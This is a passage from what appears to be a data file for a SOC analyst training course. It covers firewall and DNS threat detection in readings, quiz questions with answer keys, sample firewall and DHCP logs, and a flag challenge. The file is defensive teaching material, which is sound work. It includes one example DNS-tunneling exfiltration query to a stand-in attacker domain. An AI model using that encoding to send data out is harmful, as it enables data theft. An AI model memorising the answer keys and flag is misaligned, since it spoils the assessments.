slot (DeviceProduct in Microsoft Sentinel's CommonSecurityLog), so check which export you are reading\n- `action`: Accept, Drop, Reject, Encrypt",
        checkpoint: {
          question: "Two firewalls block the same probe to a closed port. One logs 'reject' and the scanner receives a TCP reset; the other logs 'drop' and the scanner receives nothing. What is the practical difference?",
          options: [
            "None: reject and drop are two vendor names for the same silent discard",
            "Drop gives no reply, so the scanner cannot even confirm the host exists",
            "Reject is used for inbound traffic, while drop is used for outbound",
            "Drop also bans the source IP, while reject blocks just that one packet",
          ],
          answer: 1,
          explanation:
            "A reject answers the sender (TCP reset or ICMP unreachable), which at least confirms something is there; a drop sends nothing, so the scanner just times out. They are not the same thing: the reset in the stem proves one firewall answered. Neither action is tied to traffic direction, and neither bans an address: a drop applies to the packets the rule matched, nothing more.",
        },
      },

      // ── Question 3 ──
      {
        type: "question",
        id: "fw-q3",
        question:
          "In a FortiGate firewall log, you see: action=deny, srcip=10.10.22.87, dstip=198.51.100.208, dstport=443, proto=6 (TCP), sentbyte=0, rcvdbyte=0, duration=0. What do the zero byte counters tell you about this specific event?",
        options: [
          "The session completed first; FortiGate does not count bytes on denied sessions",
          "The attempt was stopped before any data moved, so no session ever formed",
          "The syslog forwarder truncated the byte fields, so the real size is unknown",
          "The server answered with an empty response, so both counters stayed at zero",
        ],
        answer: 1,
        explanation:
          "Zero bytes in both directions with duration 0 means the policy matched the first packet (source, destination, port, protocol) and the TCP handshake never completed: no C2 data moved for this attempt. A completed session would show bytes, since counters are recorded for the traffic that actually passed. Truncation would leave the fields missing or malformed, not neatly zero in both directions alongside a zero duration. An “empty response” still needs a completed handshake, which carries bytes. The host 10.10.22.87 still needs investigating: the block stopped the connection, not whatever tried to make it.",
        xp: 20,
      },

      // ── Reading 2 ──
      {
        type: "reading",
        id: "fw-r2",
        heading: "Detecting Threats in Firewall Logs: Scans, Beacons, and Inbound Attacks",
        content:
          "A skilled attacker uses the internet the same way you do, making network connections to servers. The difference is what they're connecting to, what port they're using, and what data they send. Your firewall sees all of it. The challenge for the SOC analyst is finding the malicious needle in a haystack of millions of legitimate connections.\n\n**Port scanning signatures**\n\nBefore attacking a target, adversaries typically run reconnaissance. They scan the target's IP address on many ports to find which services are running. A port scan looks like this in firewall logs:\n\n- Many connection attempts from the **same source IP** to the **same destination IP** but on **many different destination ports** in a very short time\n- Most attempts result in **deny/drop/reject** actions (closed ports)\n- Traffic is typically **TCP SYN** packets (small payload, no full handshake)\n- Could be sequential (port 1, 2, 3... or 22, 23, 80, 443...) or random order\n\nA SIEM rule might trigger on: \"more than 50 distinct dstport values from the same srcip to the same dstip within 60 seconds\".\n\nImportant: internal-to-internal scanning (a machine inside your network scanning other internal machines) is often more alarming than external scanning, as it may indicate a compromised internal host doing lateral movement reconnaissance.\n\n**C2 beacon patterns, the ticking clock**\n\nOnce malware infects a machine, it calls home to the Command and Control (C2) server to receive instructions and report results. This \"calling home\" is called beaconing. Beacons have distinctive characteristics in firewall logs:\n\n- **Regularity**. Beacons happen at consistent time intervals. The malware is programmed to check in every 30 seconds, or every 5 minutes, or every hour. In firewall logs, you see connections to the same external IP at very regular intervals.\n- **Small, consistent payload**: the initial beacon is usually small (just a \"hello, here's my ID, any instructions?\"). Bytes values are consistently tiny unless data is being exfiltrated.\n- **Unusual ports**. C2 malware often uses port 443 (HTTPS) or port 80 (HTTP) to blend in with legitimate traffic. But some malware uses non-standard fixed ports such as 4444 (Metasploit's default), 8080 or 8888.\n- **Long-lived pattern**: the connections may continue for days, weeks, or months\n- **Non-browser User-Agent** (if HTTP/S and you have proxy logs), the HTTP request doesn't look like a normal browser\n\nA steady timer alone does not prove malice, because legitimate agents such as endpoint, sync and update clients also poll on a schedule. Weigh whether the pattern is new and whether the destination matches any software installed on the machine. An address missing from reputation lists clears nothing, since fresh attacker infrastructure is often not listed yet. When the pattern is new, no installed software explains the destination, and the timing and byte counts fit a check-in, treat it as a true positive and open the incident: finding the process with EDR is the first job of that response, not a reason to hold back the verdict.\n\nNext-generation firewalls with App-ID can sometimes detect that a connection using port 443 is not actually TLS/HTTPS. It's some other protocol tunneled inside.\n\n**Inbound threats to watch for**\n\n- **RDP brute force**: many authentication failures from external IPs to your RDP servers (port 3389). If an attacker gets in via RDP, they have full graphical access to the desktop.\n- **SSH brute force**: similar pattern on port 22 from external IPs\n- **Web application attacks**: your WAF and firewall may both see large volumes of HTTP requests from the same IP, many resulting in 4xx/5xx error responses, probing for SQL injection or vulnerabilities\n- **SMB exploitation**: connections from external IPs trying port 445 (SMB), a firewall that allows inbound port 445 from the internet has a catastrophic misconfiguration (EternalBlue/WannaCry exploited this)\n\n**Distinguishing outbound vs inbound threats**\n\nA critical mental model: the direction of the threat matters.\n\n**Inbound**: external IP trying to reach your internal systems. You are the target. Your firewall's job is to block this.\n\n**Outbound**: your internal IP connecting to an external system. Either a legitimate user/service, or a compromised internal host (malware) calling out to C2. Your firewall may allow port 80/443 outbound by default. This is the blind spot C2 malware exploits.\n\n**Lateral movement**: an internal IP scanning or connecting to other internal IPs. Your internal firewall segments (microsegmentation) should catch this, but many organizations only have a perimeter firewall.",
        checkpoint: {
          question: "Which pattern from a single internal host is most consistent with C2 beaconing?",
          options: [
            "One 3 GB upload to a foreign IP during a single ten-minute session",
            "A connection to one external IP every 60 s, each a few hundred bytes",
            "Attempts to dozens of different ports on one internal server in a minute",
            "Hundreds of short port-443 connections to many different IPs while browsing",
          ],
          answer: 1,
          explanation:
            "Beacons check in at a regular interval with small, consistent payloads to the same destination. A single 3 GB upload is a possible exfiltration, not a check-in pattern. Many ports on one server in a minute is a port scan. Many short connections to many different IPs is what ordinary web browsing looks like: the opposite of one fixed destination.",
        },
      },

      // ── Question 1 ──
      {
        type: "question",
        id: "fw-q1",
        question:
          "Your firewall logs show the following over a 90-second window from source IP 10.30.0.45: connection attempts to 10.30.0.1 on ports 22, 80, 135, 139, 443, 445, 1433, 3389, 3306, 5432, 8080, 8443, all denied by the firewall. What does this pattern most likely indicate?",
        options: [
          "An IT user checking several web services from a workstation, routine work",
          "An internal port scan from 10.30.0.45, possibly a compromised host's recon",
          "A firewall misconfiguration wrongly denying legitimate application traffic",
          "Normal Windows domain traffic (SMB, RPC and AD) between client and server",
        ],
        answer: 1,
        explanation:
          "One internal source, one destination, 12 unrelated service ports (SSH, HTTP, RPC, NetBIOS, HTTPS, SMB, MSSQL, RDP, MySQL, PostgreSQL, HTTP-Alt, HTTPS-Alt) in 90 seconds, all denied: that is the port-scan shape, and internal-to-internal scanning is a lateral-movement warning sign (unless it is an authorized IT scanner, which change management should show). Someone checking web services would touch a few web ports, not databases, RDP and SMB together. A misconfiguration denies the ports a real application uses, repeatedly, not a sweep of one-off attempts across every service. Windows domain traffic would use a handful of ports (135, 139, 445, 88, 389) and would mostly succeed, not be denied across MySQL and PostgreSQL too.",
        xp: 20,
      },

      // ── Question 2 ──
      {
        type: "question",
        id: "fw-q2",
        question:
          "Firewall logs show that internal host 10.50.0.122 makes an outbound connection to 203.0.113.202:443 every 300 seconds (exactly 5 minutes) for the past 6 hours. Each connection transfers approximately 450 bytes out and 200 bytes in, then closes. What does this pattern indicate?",
        options: [
          "Normal web browsing: it is encrypted HTTPS on port 443 like most traffic",
          "Data exfiltration: the connections have continued for six hours straight",
          "Beaconing: fixed five-minute check-ins with tiny payloads to one external IP",
          "An inbound probe: 203.0.113.202 keeps reaching the host every five minutes",
        ],
        answer: 2,
        explanation:
          "A fixed 300-second interval, ~450/200-byte payloads and one external destination over hours is the beacon shape, so treat it as possible C2 and identify the process behind it (some legitimate agents also poll on a timer, which is why you confirm before you conclude). Port 443 does not make traffic browsing: real browsing has irregular timing, varied sizes and many destinations. Six hours of 650-byte check-ins moves almost no data, so this is not exfiltration. And the internal host opens each connection outbound; the external IP is not reaching in.",
        xp: 20,
      },

      // ── Reading 3 ──
      {
        type: "reading",
        id: "fw-r3",
        heading: "Firewall Investigation Methodology and Rule Analysis",
        content:
          "A bank vault has a sophisticated alarm system. Every time someone touches the vault door, it logs the event. But the vault door is touched hundreds of times a day legitimately. The security guard's job is not to review every single log line: that is impossible. Their job is to find the patterns that indicate someone is testing the lock, probing for weaknesses, or has managed to open it when they shouldn't have.\n\nFirewall analysis is the same discipline. In a medium-sized enterprise, firewalls generate millions of log events per day. The SOC analyst needs efficient methods to find signal in all that noise.\n\n**Starting an investigation: what triggered the alert?**\n\nMost firewall investigations start with a SIEM alert, not raw log browsing. The alert tells you something anomalous was detected. Common starting points:\n- Threat intelligence match: a connection to/from a known malicious IP or domain\n- Volume anomaly: unusual spike in bytes transferred from a normally quiet machine\n- Policy violation: traffic on a port that should never appear (e.g., internal machine connecting to external on port 4444)\n- IDS/IPS signature: the NGFW's built-in intrusion detection fired on content inside a packet\n\n**Pivot: from alert to investigation**\n\nOnce you have a suspicious source IP (srcip), you pivot:\n\n1. **What else has this IP done?** Search all firewall logs for this srcip over the last 24 hours. What other destinations did it contact? What ports? Were any blocked?\n\n2. **What machine is this?** Look up the srcip in your DHCP logs or asset inventory to find the hostname and who owns the machine.\n\n3. **Has this destination IP (dstip) been contacted by others?** If one machine contacts a suspicious external IP, check whether other machines also contacted the same IP. If 20 machines all connect to 198.51.100.208:443 at regular intervals, you likely have a widespread malware infection.\n\n4. **What does threat intelligence say about the external IP?** Check VirusTotal, AbuseIPDB, and your SIEM's built-in threat feeds. If it is categorized as \"Malware C2\", the investigation becomes a confirmed incident.\n\n5. **What application/service?** If you have App-ID or proxy integration, determine the actual application. Is port 443 traffic actually HTTPS (benign-looking) or is it a known C2 framework tool like Cobalt Strike or Metasploit HTTPS listener?\n\n**Rule hit analysis**\n\nFirewall policies contain dozens or hundreds of rules. Rules are evaluated top-to-bottom, and the first matching rule wins. Monitoring rule hit counts reveals:\n- **High-hit deny rules**: which traffic is being blocked most often? High hits on an inbound-deny rule from diverse external IPs may indicate scanning activity against your perimeter.\n- **Permissive rules with unexpected traffic**: a rule that was created for a specific application but is now seeing traffic on unexpected ports. Someone may be using it as a bypass.\n- **Shadowed and unused rules**: a rule placed below a broader rule that already catches its traffic can never match (it is shadowed); a rule with zero hits may be shadowed, duplicated or outdated. Rules that used to have hits but suddenly stopped may indicate a service has moved.\n\n**Containment actions via firewall**\n\nWhen you confirm malicious activity, your firewall is a key containment tool:\n- **Block specific external IP**: add a deny rule for the malicious destination IP (C2 server). This may interrupt active malware but does not remove it from the endpoint.\n- **Block source IP**: if you identify an attacking external IP (scanning, brute force), block it inbound.\n- **Quarantine segment**: if a machine is confirmed compromised, work with network operations to move it to an isolated VLAN that has no access to the internal network (only access to the SOC's analysis systems).\n- **Emergency rule**: add a temporary \"log and alert\" rule above existing rules to capture all traffic from a suspicious internal IP in high resolution while you investigate.",
      },

      // ── Log Analysis ──
      {
        type: "log_analysis",
        id: "fw-la1",
        heading: "Analyzing a Blocked Outbound C2 Connection",
        context:
          "Your SIEM (Wazuh) has raised a 'Threat Intel Match: Known C2 Infrastructure' alert. A FortiGate firewall has blocked an outbound connection from an internal workstation; the log event below was generated by the FortiGate, decoded by Wazuh (FortiGate keys under data.*) and matched by a Wazuh rule.\n\n**What the SIEM's enrichment adds:** the destination 198.51.100.208 is listed on the Emerging Threats, AbuseIPDB and VirusTotal feeds, tagged cobalt-strike, c2 and malware-distribution (high confidence). The SIEM has no asset record for 10.10.22.87 yet.\n\nAnalyze the log to understand what happened and identify the key indicators.",
        event: {
          id: "evt-fw-c2-block-001",
          ts: "2026-06-24T14:33:08.000Z",
          source: "firewall",
          event_type: "net_blocked",
          hostname: "fortigate-core-01.caldersteel.example",
          severity: "critical",
          vendor: "Wazuh",
          raw: {
            timestamp: "2026-06-24T14:33:08.000+0000",
            "rule.id": "100231",
            "rule.level": "12",
            "rule.description": "FortiGate: outbound connection to a threat-intel listed address denied",
            "rule.groups": ["fortigate", "threat_intel"],
            "rule.pci_dss": ["10.6.1", "11.4"],
            "rule.nist_800_53": ["SI-3", "SI-4"],
            "agent.name": "wazuh-manager",
            "agent.id": "000",
            "decoder.name": "fortigate-firewall-v6",
            "data.devname": "fortigate-core-01",
            "data.type": "traffic",
            "data.subtype": "forward",
            "data.logid": "0000000013",
            "data.level": "notice",
            "data.vd": "root",
            "data.eventtime": "1782311588000000000",
            "data.action": "deny",
            "data.srcip": "10.10.22.87",
            "data.srcport": "54291",
            "data.srcmac": "00:1a:2b:3c:4d:5e",
            "data.srcintf": "internal-vlan22",
            "data.dstip": "198.51.100.208",
            "data.dstport": "443",
            "data.dstintf": "wan1",
            "data.proto": "6",
            "data.policyid": "41",
            "data.policyname": "Block_Outbound_ThreatIntel_C2",
            "data.sentbyte": "0",
            "data.rcvdbyte": "0",
            "data.duration": "0",
            "data.srccountry": "Reserved",
            "data.dstcountry": "Netherlands",
          },
        },
        questions: [
          {
            question:
              "The firewall blocked this connection. Does this mean the threat is resolved and no further action is needed?",
            options: [
              "Yes: the deny cut the attacker off, so the alert can be closed as contained",
              "No: whatever made the call is likely still running; investigate and isolate the host",
              "No: add the IP to the proxy blocklist as well, then watch for further attempts",
              "Yes: a denied first call means the payload failed and will not try again",
            ],
            answer: 1,
            explanation:
              "A firewall deny stops one network connection, not the code that made it. Whatever on 10.10.22.87 tried to reach a known Cobalt Strike server is most likely still installed and will retry, may already have persistence, may switch to a C2 address that is not on any feed, and may have done other things before this alert. So the host must be isolated and investigated with EDR. Closing as “contained” and “the payload failed and will not try again” both mistake a blocked connection for a removed infection. Adding the IP to the proxy blocklist is a reasonable extra control, but on its own it leaves an infected endpoint in service.",
            xp: 25,
          },
          {
            question:
              "Following the pivot steps, which search best tells you whether this is one infected machine or a wider infection?",
            options: [
              "Search all firewall logs for other traffic using source port 54291",
              "Search all firewall logs for other internal hosts contacting 198.51.100.208",
              "Search all firewall logs for every outbound connection to port 443",
              "Search DHCP logs for 198.51.100.208 to find the employee who owns it",
            ],
            answer: 1,
            explanation:
              "If other internal hosts also contacted the C2 address 198.51.100.208, the infection is wider than one workstation. That is the reading's “has this destination been contacted by others?” pivot. Source port 54291 is an ephemeral port chosen for this one connection; other traffic using it is coincidence, not related activity. Every outbound connection to 443 is most of your web traffic and tells you nothing. DHCP maps your own internal addresses to machines; 198.51.100.208 is an external server, so it will never be in your DHCP logs.",
            xp: 25,
          },
        ],
      },

      // ── Flag ──
      {
        type: "flag",
        id: "fw-flag1",
        prompt:
          "The FortiGate denied an outbound connection from 10.10.22.87 (srcmac 00:1a:2b:3c:4d:5e) to the C2 server. You have decided to isolate that machine, and you pulled the DHCP server's lease record for the address to find out what it is. What is the machine's hostname?",
        answer: "WKSTN-ACCT-087",
        hint: "The firewall only knows the machine by IP and MAC. Read the client fields of the DHCP lease record; the DHCP server's own name is not the answer.",
        event: {
          id: "evt-fw-flag1-dhcp-001",
          ts: "2026-06-24T08:02:41.000Z",
          source: "dhcp",
          event_type: "dhcp_lease",
          hostname: "dhcp-01.caldersteel.example",
          src_ip: "10.10.22.87",
          severity: "informational",
          vendor: "Windows DHCP Server",
          raw: {
            "event.code": "11",
            "dhcp.event_type": "renew",
            "dhcp.client_ip": "10.10.22.87",
            "dhcp.client_hostname": "WKSTN-ACCT-087",
            "dhcp.mac": "001A2B3C4D5E",
            "dhcp.lease_duration_hours": "8",
          },
        },
        xp: 35,
      },
      // ── Analyst Choice ──
      {
        type: "analyst_choice" as const,
        id: "fw-ac1",
        heading: "Verdict: C2 Beacon or Legitimate Software Update?",
        scenario: "2:07 AM. A FortiGate alert shows workstation WKSTN-SALES-032 making outbound connections to 198.51.100.119 on port 443. Searching the last six hours you find the first one at 20:03: two hours after m.kim@caldersteel.example logged off, and roughly one every 4 minutes since, each lasting 2-3 seconds. The destination does not belong to any vendor or service in the asset's software inventory, and it appears on no reputation blocklist. WHOIS shows 198.51.100.119 belongs to AS64496, a VPS hosting provider. What is your verdict?",
        event: {
          id: "evt-fw-ac-001",
          ts: "2026-06-25T02:07:12.000Z",
          source: "firewall" as const,
          vendor: "FortiGate",
          event_type: "net_connection" as const,
          severity: "high" as const,
          hostname: "WKSTN-SALES-032",
          user_email: "m.kim@caldersteel.example",
          description: "Repeated outbound HTTPS connections from a sales workstation outside business hours",
          mitre_technique: "T1071.001",
          mitre_tactic: "Command and Control",
          raw: {
            date: "2026-06-25",
            time: "02:07:12",
            devname: "fortigate-core-01",
            devid: "FG200FTK22004871",
            eventtime: 1782353232000000000,
            tz: "+0000",
            logid: "0000000013",
            type: "traffic",
            subtype: "forward",
            level: "notice",
            vd: "root",
            srcip: "10.10.4.32",
            srcport: 49821,
            srcintf: "internal-vlan4",
            srcintfrole: "lan",
            dstip: "198.51.100.119",
            dstport: 443,
            dstintf: "wan1",
            dstintfrole: "wan",
            srccountry: "Reserved",
            dstcountry: "Netherlands",
            sessionid: 88130427,
            proto: 6,
            action: "close",
            policyid: 12,
            policytype: "policy",
            service: "HTTPS",
            trandisp: "snat",
            app: "SSL",
            duration: 2,
            sentbyte: 812,
            rcvdbyte: 312,
            sentpkt: 7,
            rcvdpkt: 5,
          },
        },
        correct_verdict: "true_positive",
        explanation: "This is a true positive C2 beacon. Timers alone do not prove malice (EDR, MDM, chat and sync clients also poll every few minutes around the clock) so the verdict rests on the combination: (1) the behavior is new, starting at 20:03 after the user had left, rather than a long-standing pattern; (2) a steady ~4-minute interval with tiny payloads (812 bytes sent, 312 received) is a check-in, not a user doing work; (3) the destination sits on a hosting provider's network (AS64496, a VPS hosting provider) and matches no software installed on the machine, so no legitimate agent explains it; (4) its absence from every reputation list is not reassuring, because fresh C2 infrastructure is often not on any list yet. Identifying the process making the connections on WKSTN-SALES-032 with EDR is the first job of the incident this verdict opens, not a reason to hold the verdict back.",
        fp_trap: "The destination IP has no reputation hits on VirusTotal or other blocklist services. Many analysts close beacon alerts when the IP is 'clean'. But C2 infrastructure is constantly rotated precisely to stay off blocklists. The combination of precise interval, tiny payload size, and after-hours timing is a stronger signal than any reputation database.",
        xp: 30,
      },

    ],
  },

  // ─────────────────────────────────────────────
  // ROOM 4 — DNS Investigation
  // ─────────────────────────────────────────────
  {
    id: "dns-investigation",
    title: "DNS Investigation",
    description:
      "Uncover the hidden intelligence in DNS logs. Detect DGA domains, DNS exfiltration tunnels, fast flux C2, typosquatting, and analyze Sysmon Event ID 22 to identify malicious processes calling home.",
    difficulty: "intermediate",
    category: "Threat Detection",
    estimatedMinutes: 40,
    xp: 175,
    icon: "🌐",
    prerequisites: ["networking-protocols", "siem-fundamentals"],
    tasks: [
      // ── Reading 1 ──
      {
        type: "reading",
        id: "dns-r1",
        heading: "DNS: The Phone Book That Logs Every Call",
        content:
          "Imagine a phone book where every time someone looks up a number, the operator writes down: who made the call, what name they looked up, what number they found, and what time it was. Now imagine that every single device on your network (every laptop, server, printer, phone, and smart thermostat) has to make a call to this operator before connecting to anything on the internet.\n\nThat is DNS (Domain Name System), and it is possibly the most underutilized source of threat intelligence in many SOC environments. DNS translates human-readable names (www.google.com) into IP addresses that computers understand (142.250.185.46). Before your browser can load any website, your computer must first ask a DNS resolver \"what is the IP address for this domain?\" Almost every process that reaches out to the internet by name generates a DNS query first (malware that uses a hard-coded IP does not).\n\n**Why DNS is investigative gold**\n\nMalware, when it runs on a machine, almost always needs to communicate with the attacker's infrastructure. To do that, it needs to resolve a domain name to an IP address. This DNS query happens even if the subsequent connection is encrypted. Even if the firewall blocks the final connection, the DNS query may still be logged.\n\nThis means DNS logs are a window into the intent of every process on your network, before encryption and before the actual connection.\n\n**Core DNS log fields**\n\n- **Query Name (QNAME)**: the domain being looked up. This is the most important field. What domain is being queried?\n- **Query Type (QTYPE)**: which kind of record is being asked for. The common ones every analyst should recognize: **A** (maps a name to an IPv4 address), **AAAA** (maps a name to an IPv6 address), **CNAME** (an alias pointing one name at another name), **MX** (the mail server responsible for a domain), **NS** (which name servers are authoritative for a domain), **PTR** (a reverse lookup: turns an IP address back into a hostname, which analysts use constantly when pivoting from a suspicious IP to identify what it claims to be), **SOA** (Start of Authority: administrative metadata for a DNS zone), and **TXT** (free-form text records, e.g. the SPF and DKIM records used for email authentication). Attackers abuse **TXT** and **NULL** records to smuggle data out via DNS tunneling, while sudden **NS** or **PTR** anomalies can betray DNS hijacking or fast-flux C2 infrastructure.\n- **Response (RDATA)**: what IP address (or other record) was returned\n- **Response Code (RCODE)**: NOERROR (found), NXDOMAIN (domain does not exist), SERVFAIL (error), REFUSED (server refused query)\n- **Client IP**: which internal machine made the query\n- **Timestamp**: when the query was made\n- **DNS Resolver**: which DNS server answered the query (your internal resolver or a public one). Direct queries to 8.8.8.8 that bypass your corporate resolver are a red flag.\n\n**Sysmon Event ID 22: DNS query logging on Windows**\n\nMicrosoft Sysinternals Sysmon, when deployed on Windows endpoints, generates **Event ID 22** for DNS queries that go through the Windows DNS client, which is how almost all programs resolve names (a tool that builds its own DNS packets or uses DNS over HTTPS bypasses it). This is incredibly powerful because it links:\n- **The DNS query** (what domain was queried)\n- **The process making the query** (which program on the computer initiated it)\n- **The result** (what IP was returned, or NXDOMAIN)\n\nThis answers the question \"which process is calling home to this domain?\", something network-level DNS logs cannot answer (they show the machine's IP, not the specific process). Sysmon Event 22 key fields:\n- `winlog.event_data.Image`: full path to the executable making the DNS query (e.g., C:\\Windows\\System32\\svchost.exe or C:\\Users\\alice\\AppData\\Roaming\\Update.exe)\n- `winlog.event_data.QueryName`: the domain being queried\n- `winlog.event_data.QueryResults`: the answers returned (addresses, and CNAMEs with a type: prefix), or \"-\" when there is no answer. A name that does not exist (NXDOMAIN) shows QueryResults \"-\" with `winlog.event_data.QueryStatus` 9003\n- `winlog.event_data.QueryStatus`: 0 for success, or a Windows DNS error code such as 9003 for NXDOMAIN\n- `winlog.event_data.ProcessId`: process ID\n- `event.code` = \"22\": the Sysmon event ID",
        checkpoint: {
          question: "Your corporate resolver logged a query from 10.20.30.44 for a suspicious domain. Which question can Sysmon Event ID 22 on that host answer that the resolver log cannot?",
          options: [
            "Which IP address the suspicious domain resolved to",
            "Which program on the host made the DNS query",
            "Which internal machine sent the query to the resolver",
            "Which DNS server answered the query for the host",
          ],
          answer: 1,
          explanation:
            "The resolver sees queries arriving from a machine's IP, so it cannot tell which process asked. Sysmon Event 22 runs on the endpoint and records the Image: the executable that made the query. The resolved IP (RDATA), the client IP and the answering resolver are all fields the network-level DNS log already has.",
        },
      },

      // ── Reading 2 ──
      {
        type: "reading",
        id: "dns-r2",
        heading: "DNS Attack Techniques: DGA, Tunneling, Fast Flux, and Typosquatting",
        content:
          "A city has thousands of streets. If a criminal uses a specific safe house, the police can watch that address. But what if the criminal has a way to generate a new safe house address every day from a secret algorithm? The police would never be able to pre-block all possible addresses. This is exactly what Domain Generation Algorithms do for malware.\n\n**Domain Generation Algorithms (DGA)**\n\nDGA is a technique used by sophisticated malware to generate hundreds or thousands of random-looking domain names algorithmically. The malware uses the current date and a secret seed value to calculate which domain names to try. Only the attacker knows the same algorithm and registers the \"winning\" domain for that day. All the other generated domains are unregistered and will return NXDOMAIN.\n\nDGA domains look like this:\n- xk3m9qa7vb2cn4wp.com\n- 4t8jhd2msq0vbne9.net\n- r7p1a3x5m2bk0nwq.org\n\nCharacteristics of DGA traffic in DNS logs:\n- **High NXDOMAIN volume**: the infected machine queries many non-existent domains (all the wrong DGA outputs for the day) before finding the one that resolves. An NXDOMAIN storm (many failed DNS queries in quick succession) is a classic DGA indicator.\n- **Algorithmically random-looking domains**: high entropy names with unusual letter distributions\n- **All queries from the same process**: Sysmon Event 22 will show the malware process making all these queries\n\n**DNS Tunneling / DNS Exfiltration**\n\nDNS is almost never blocked by firewalls. Every network needs DNS to function. Clever attackers exploit this by encoding data inside DNS queries themselves. Instead of making a normal query, the malware encodes stolen data as subdomains:\n\n`V2luZG93c1Bhc3N3b3Jk.attacker-c2.com` (Base64 encoded stolen data as a subdomain)\n\nThe attacker's DNS server receives these queries, decodes the subdomain, and reassembles the stolen data. This works even when all outbound TCP connections are blocked. It only needs UDP port 53 (DNS).\n\nDNS tunneling signatures:\n- **Unusually long subdomain labels**. Legitimate domains rarely have subdomains longer than 20-30 characters. Exfiltration subdomains may be 50-100+ characters.\n- **High query volume to same root domain**: many queries all going to randomstring1.attacker.com, randomstring2.attacker.com, etc.\n- **High entropy subdomains**: base64/hex encoded data looks random with very high character entropy\n- **Unusual query types**. TXT and NULL record queries are used in some DNS tunneling tools (iodine, dnscat2)\n\n**Fast Flux**\n\nFast flux is a technique where the IP address behind a malicious domain changes extremely rapidly, sometimes every few minutes. Legitimate websites might update their DNS records a few times a year. A fast flux domain might change A records every 60-300 seconds and use dozens or hundreds of different IP addresses (often botnet machines acting as proxies).\n\nFast flux makes it very hard to block C2 by IP address, by the time you add a block rule, the IP has already changed. Indicators:\n- Very low TTL values (60 seconds or less) in DNS responses\n- Many different IPs returned for the same domain over time\n- IPs are distributed across many countries and different ISPs\n- No stable hosting relationship for the domain\n\n**Typosquatting**\n\nTyposquatting is registering domain names that look almost identical to legitimate trusted domains, relying on users mistyping or not noticing small differences:\n- micros0ft.com (zero instead of letter o)\n- paypa1.com (number 1 instead of letter l)\n- amazon-support.com (hyphenated with generic keyword)\n- gooogle.com (extra letter)\n- arnazon.com (rn looks like m at small font sizes)\n\nIn phishing campaigns, users receive links to these typosquatted domains and believe they are visiting the real site. In SOC investigations, DNS logs showing queries to typosquatted versions of your own company domain or trusted partners are a sign of phishing infrastructure targeting your users.\n\n**DNS Sinkholes**\n\nA DNS sinkhole is a security control where known malicious domains are redirected to a safe IP address (often 0.0.0.0 or a security team-controlled server) instead of returning the real malicious IP. When your DNS resolver has a sinkhole list (often from threat intelligence feeds), any malware trying to contact a known C2 domain gets redirected to the sinkhole IP: the connection fails harmlessly. More importantly, the sinkhole logs which internal machines queried the bad domain, creating a list of potentially infected hosts for the SOC to investigate.",
        checkpoint: {
          question: "Which DNS pattern from one host fits a DGA infection rather than DNS tunneling, fast flux or typosquatting?",
          options: [
            "Many queries carrying long encoded subdomains under one registered domain",
            "Bursts of NXDOMAIN for many random-looking domains until one finally resolves",
            "One domain whose A record changes every minute to IPs in many countries",
            "Lookups of a domain that is one letter off from your company's real domain",
          ],
          answer: 1,
          explanation:
            "DGA malware generates many domains, most unregistered, so it produces an NXDOMAIN storm until it hits the one the attacker registered. Long encoded subdomains under a single domain are the tunneling signature. One domain rotating through IPs in many countries is fast flux. A domain one letter off from a real one is typosquatting, usually phishing infrastructure.",
        },
      },

      // ── Question 1 ──
      {
        type: "question",
        id: "dns-q1",
        question:
          "Your DNS monitoring detects that workstation 10.20.30.44 queried 312 domains in 4 minutes, 309 of which returned NXDOMAIN. The queried domains look like: q7xk2j9m.com, v4p8a3b1.net, r6m0n2k5.org. What is the most likely explanation?",
        options: [
          "The user is browsing many sites at once; browsers routinely open dozens of tabs and generate hundreds of background lookups",
          "DGA malware cycling through generated domains to find its C2 server, with almost all of them returning NXDOMAIN",
          "The DNS server is malfunctioning and wrongly returning NXDOMAIN for legitimate domains after a cache corruption",
          "An authorized penetration test using subdomain enumeration, which produces this NXDOMAIN volume and random naming",
        ],
        answer: 1,
        explanation:
          "This is a textbook DGA pattern: (1) High volume of DNS queries in a short time, 312 queries in 4 minutes is ~78 queries/minute. Normal web browsing generates far fewer. (2) Overwhelming NXDOMAIN rate: 309/312 (99%) non-existent domains. Normal browsing returns a very high resolution success rate. (3) Domain structure: q7xk2j9m.com, v4p8a3b1.net, r6m0n2k5.org all exhibit high entropy, no meaningful words, and short random-character format. This is algorithmically generated, not human-chosen names. The machine is infected with DGA malware cycling through generated domain names looking for the one currently registered by the attacker.",
        xp: 20,
      },

      // ── Question 3 ──
      {
        type: "question",
        id: "dns-q3",
        question:
          "During a DNS investigation you notice that the domain c2.attacker-infra.net resolves to a different IP address every 90 seconds, and the IP addresses belong to residential ISPs in many different countries. What technique does this describe?",
        options: [
          "CDN load balancing: large sites rotate their edge-server IPs frequently, so this is expected",
          "Fast Flux: rapidly changing DNS records across botnet proxies, making the C2 hard to block by IP address",
          "DNS round-robin: a normal load-spreading technique that cycles through a fixed pool of server IPs",
          "DNSSEC failure: a broken validation chain returns a different random IP on almost every query",
        ],
        answer: 1,
        explanation:
          "Fast flux has two defining characteristics: (1) Very rapid IP changes, legitimate CDNs change IPs too, but not every 90 seconds. (2) IPs belonging to residential ISPs in many countries. These are not datacenter IPs hosting servers; they are compromised home computers (botnet nodes) acting as traffic relay proxies. Standard CDN load balancing uses dedicated datacenter IPs that remain stable for hours or days. DNS round-robin changes infrequently. Fast flux is specifically an evasion technique designed to make IP-based blocking ineffective, by the time a security team adds a block rule for the current IP, the attacker has already moved to a different compromised node.",
        xp: 20,
      },

      // ── Reading 3 ──
      {
        type: "reading",
        id: "dns-r3",
        heading: "DNS Investigation Workflow: From NXDOMAIN Storm to Confirmed Malware",
        content:
